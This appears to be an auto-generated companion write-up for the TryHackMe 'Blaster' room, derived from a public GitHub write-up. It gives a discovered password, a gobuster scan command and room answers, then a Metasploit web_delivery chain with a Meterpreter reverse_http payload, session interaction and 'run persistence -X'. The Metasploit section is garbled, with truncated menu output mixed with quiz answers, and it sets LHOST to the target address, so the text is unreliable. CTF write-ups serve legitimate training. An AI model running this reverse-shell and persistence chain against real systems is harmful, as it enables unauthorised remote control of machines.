# Blaster

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DF5FE7809B8C7C83`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Blaster.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Blaster.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

~~{target_ip}/retro/index.php/2019/12/09/ready-player-one/~~ comment -> Leaving myself a note here just in case I forget how to spell it: parzival

## Concept

~~{target_ip}/retro/index.php/2019/12/09/ready-player-one/~~ comment -> Leaving myself a note here just in case I forget how to spell it: parzival

## Objective

Reproduce the documented solution for Blaster and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- gobuster
- metasploit

## Tools

gobuster, python, file

## Phases

### analysis: gobuster

~~{target_ip}/retro/index.php/2019/12/09/ready-player-one/~~ comment -> Leaving myself a note here just in case I forget how to spell it: parzival

```bash
gobuster dir --url http://{target_ip} -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt -t 30 -k -x py,html,txt
```

### analysis: metasploit

Id Name 0 Python 1 PHP 2 PSH 3 Regsvr32 4 pubprn 5 SyncAppvPublishingServer 6 PSH (Binary) 7 Linux 8 Mac OS X ==copy in cmd compomised before== enter, enter How many ports are open on our target system? *2* Looks like there's a web server running, what is the title of the page we discover when browsing to it? *IIS Windows Server* Interesting, let's see if there's anything else on this web server by fuzzing it. What hidden directory do we discover?*/retro* Navigate to our discovered hidden direct

**Expected:** msfconsole -q
...
use exploit/multi/script/web_delivery
...
show options
...
show targets
...
set target PSH
...
set LHOST {target_ip}
...
set LPORT 1234
...
set payload windows/meterpreter/reverse_http
...
run -j
...
show sessions
...
sessions -i 1
...
run persistence -X

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Blaster.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Blaster.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
